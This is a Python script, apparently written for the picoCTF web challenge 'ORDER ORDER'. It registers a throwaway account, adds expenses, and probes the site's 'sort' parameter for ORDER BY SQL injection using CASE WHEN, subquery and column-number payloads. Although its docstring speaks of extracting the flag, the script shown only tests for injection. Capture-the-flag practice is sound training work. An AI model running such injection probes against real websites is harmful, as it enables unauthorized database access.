#!/usr/bin/env python3
"""
Exploit for "ORDER ORDER" - picoCTF Web Challenge
Injects SQL via ORDER BY clause to extract the flag
"""

import requests
import sys
import time
import random
import string
import urllib.parse
import re

BASE_URL = "http://crystal-peak.picoctf.net:51732"

def random_username():
    return "user" + str(int(time.time())) + ''.join(random.choices(string.digits, k=4))

class Exploit:
    def __init__(self):
        self.session = requests.Session()
        self.username = None
        self.logged_in = False

    def signup(self):
        """Register a new user"""
        self.username = random_username()
        data = {
            "username": self.username,
            "email": f"{self.username}@test.com",
            "password": "pass123"
        }
        r = self.session.post(f"{BASE_URL}/signup", data=data, allow_redirects=True)
        # Check if signup was successful
        if "Signup successful" in r.text:
            print(f"[+] Signup successful: {self.username}")
            return True
        elif "Username already exists" in r.text:
            # Try again with a new username
            return self.signup()
        print(f"[-] Signup failed. Status: {r.status_code}")
        print(f"  Response: {r.text[:300]}")
        return False

    def login(self):
        """Login with the created user"""
        data = {
            "username": self.username,
            "password": "pass123"
        }
        r = self.session.post(f"{BASE_URL}/login", data=data, allow_redirects=False)
        if "Login successful" in r.text or r.status_code == 200:
            print(f"[+] Login successful: {self.username}")
            self.logged_in = True
            return True
        print(f"[-] Login failed: {r.text[:200]}")
        return False

    def add_expense(self, description, amount, date):
        """Add an expense"""
        data = {
            "description": description,
            "amount": str(amount),
            "date": date
        }
        r = self.session.post(f"{BASE_URL}/expenses", data=data)
        return "Expense added" in r.text

    def get_expenses(self, params=None):
        """Get the list of expenses"""
        if params is None:
            params = {}
        r = self.session.get(f"{BASE_URL}/expenses", params=params)
        return r.text

    def get_expense_order(self, params=None):
        """Get the order of expense descriptions as displayed"""
        html = self.get_expenses(params)
        # Extract all <td> elements - but we only want descriptions
        # Patterns: rows in tbody
        descriptions = re.findall(r'<tbody>(.*?)</tbody>', html, re.DOTALL)
        if descriptions:
            rows = re.findall(r'<tr>(.*?)</tr>', descriptions[0], re.DOTALL)
            result = []
            for row in rows:
                tds = re.findall(r'<td>(.*?)</td>', row)
                if tds:
                    result.append(tds[0])  # First td is description
            return result
        return []

    def test_order_by(self):
        """Test if sort parameter affects SQL ORDER BY"""
        # First, add several items with distinct descriptions in different orders
        test_items = [
            ("A_test_first", 10, "2024-01-01"),
            ("B_test_second", 20, "2024-01-02"),
            ("C_test_third", 30, "2024-01-03"),
        ]
        for desc, amt, date in test_items:
            self.add_expense(desc, amt, date)

        # Check insertion order (should be A, B, C)
        print("\n[*] Normal order (no sort):")
        order = self.get_expense_order()
        print(f"  {order[-10:] if len(order) > 10 else order}")
        
        # Try sort=description (should be A, B, C still)
        print("\n[*] Sort by description ASC:")
        order_asc = self.get_expense_order({"sort": "description ASC"})
        print(f"  {order_asc[-10:] if len(order_asc) > 10 else order_asc}")
        
        # Try sort=description DESC
        print("\n[*] Sort by description DESC:")
        order_desc = self.get_expense_order({"sort": "description DESC"})
        print(f"  {order_desc[-10:] if len(order_desc) > 10 else order_desc}")
        
        # Check if sorting is different
        if order_asc != order_desc:
            print("[+] Sort parameter AFFECTS the order! SQL injection likely works!")
        else:
            print("[-] Sort parameter does NOT affect order")
            
        # Try different SQL injection tests
        payloads = [
            # ORDER BY injection tests
            ("CASE WHEN 1=1 THEN description ELSE amount END", "CASE true"),
            ("CASE WHEN 1=2 THEN description ELSE amount END", "CASE false"),
            ("(SELECT 1)", "subquery"),
            ("1", "numeric 1"),
            ("1,2", "numeric 1,2"),
        ]
        
        for payload, desc in payloads:
            encoded = urllib.parse.quote(payload)
            url = f"{BASE_URL}/expenses?sort={encoded}"
            r = self.session.get(url)
            if r.status_code == 200:
                # Check if the page loads normally
                has_error = "error" in r.text.lower() or "exception" in r.text.lower() or "traceback" in r.text.lower()
                print(f"  Payload '{desc}': {'ERROR' if has_error else 'OK'}")
            else:
                print(f"  Payload '{desc}': status {r.status_code}")

if __name__ == "__main__":
    exp = Exploit()
    
    print("[*] Signing up...")
    if not exp.signup():
        sys.exit(1)
    
    print("[*] Logging in...")
    if not exp.login():
        sys.exit(1)
    
    print("[*] Testing SQL injection...")
    exp.test_order_by()
